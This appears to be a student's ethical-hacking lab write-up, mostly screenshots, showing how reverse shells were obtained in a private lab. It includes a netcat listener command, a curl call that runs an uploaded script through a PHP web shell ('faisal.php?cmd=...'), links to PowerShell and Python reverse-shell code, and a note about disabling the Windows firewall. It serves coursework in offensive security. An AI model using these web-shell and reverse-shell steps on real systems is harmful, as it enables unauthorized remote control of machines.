
![image](https://user-images.githubusercontent.com/60196040/132726590-6fb4ade6-5c2b-4f42-af88-6e8fd77c13f0.png)

* 1- i start wireshark on `eth0 port 4449`

* 2- i `ssh faisal.alghamdi@cyber@10.0.17.208` then i run `pwd` and `whoami` and `ls /`

* 3- i follow the TCP stream 

![image](https://user-images.githubusercontent.com/60196040/139776231-c6d7f610-95d2-49cf-8078-ac81d53b4cbc.png)



![image](https://user-images.githubusercontent.com/60196040/132727392-7353d589-d8cf-40a5-b34e-ee30c932cd31.png)

* I created `faisal4.sh` script to put it in 10.0.5.25 

![image](https://user-images.githubusercontent.com/60196040/139776551-88da729b-850c-4b4f-bfc3-4655ac9364f3.png)



![image](https://user-images.githubusercontent.com/60196040/132727933-ea3bcc75-0ba6-41a3-a1b1-e28caf208443.png)


* After i push the file to ftp upload i chmod+777 to execute it 

![image](https://user-images.githubusercontent.com/60196040/139776667-5cc85ecb-f94e-4b3c-a243-6fe999e63675.png)




![image](https://user-images.githubusercontent.com/60196040/132728186-af5721c6-e115-45e3-b33b-7c2872bc2d83.png)

I start listener by `nc -nlv -p 4449` 

![image](https://user-images.githubusercontent.com/60196040/139776944-91cd7c83-492e-4771-b13d-cf64ebb4900d.png)

I run `curl http://10.0.5.25/upload/faisal.php?cmd=./faisal4.sh`

![image](https://user-images.githubusercontent.com/60196040/139776966-56169232-5191-49a6-ac61-a9ebb5fc7fbb.png)



![image](https://user-images.githubusercontent.com/60196040/132728622-ea9f33da-1c8e-4f37-b9dd-872a7ee3c144.png)



* 1- on kali box i listen on `port 4449`

* 2- from widows i run this command use cmd.exe

[RESORCE PAGE CODE](https://github.com/faisal-alghamdi/SEC-335-ETH/blob/main/powershell%20code)

* 3- Note I disabled the firewall on windows 
 


![image](https://user-images.githubusercontent.com/60196040/139777638-bd372fce-0a1e-4e7b-a850-f2dd4c7e444f.png)



![image](https://user-images.githubusercontent.com/60196040/132728823-82df2e64-662c-474c-8f73-a5aaebfe700a.png)


* 1- on kali box i listen on `port 4449`

* 2- from `faisal.alghamdi@cyber@10.0.17.208` i run this command [RESORCE PAGE CODE](https://github.com/faisal-alghamdi/SEC-335-ETH/blob/main/python%20reverse%20shell)

`I GOT SHELL`

![image](https://user-images.githubusercontent.com/60196040/139778132-f0704e97-03ce-4133-bbed-fbc0ecaa1cfd.png)



